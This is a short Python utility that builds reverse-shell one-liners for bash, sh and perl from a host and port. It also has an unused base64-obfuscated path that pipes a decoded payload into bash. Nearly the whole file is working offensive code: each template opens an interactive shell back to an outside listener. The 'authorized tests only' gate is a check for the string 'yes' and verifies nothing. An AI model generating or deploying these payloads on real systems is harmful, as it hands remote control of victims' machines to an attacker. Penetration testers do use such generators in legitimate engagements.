import base64

SHELLS = {
    "bash": "bash -i >& /dev/tcp/{h}/{p} 0>&1",
    "sh": "sh -i >& /dev/tcp/{h}/{p} 0>&1",
    "perl": "perl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
}


def reverse_shell(host, port, shell, allowed):
    if allowed != "yes":
        raise ValueError("Reverse shells are for authorized tests only.")
    if "{b64}" in SHELLS[shell]:
        payload = base64.b64encode(f"bash -i >& /dev/tcp/{host}/{port} 0>&1".encode()).decode()
        return f"echo {payload}|base64 -d|bash"
    return SHELLS[shell].replace("{h}", host).replace("{p}", str(port))
